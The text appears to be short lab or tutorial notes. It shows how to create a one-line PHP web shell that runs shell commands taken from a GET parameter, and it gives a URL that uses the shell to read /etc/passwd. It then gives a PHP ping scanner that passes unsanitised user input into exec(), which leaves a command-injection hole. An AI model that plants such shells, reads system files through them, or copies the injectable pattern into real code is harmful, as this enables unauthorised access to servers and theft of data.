** Create PHP Shell that allows command execution through GET request **

- Create PHP file

`sudo vim /var/www/html/test.php`

`<?php system($_GET['cmd']);?>`

Close and save

- Send GET request for /etc/passwd

`http://target-ip/test.php?cmd=cat%20/etc/passwd`

**Create PHP ping scanner**

- Edit the same file

`<?php`

`$ip = $_GET['ip'];`

`exec('ping -c3 ' .$ip, $outcome, $status);`

    `if (0 == $status) {`

         `$status = "alive";`

    `} else {`

         `$status = "dead";`
    `}`

    `echo "The IP address, $ip, is " .$status;`
`?>`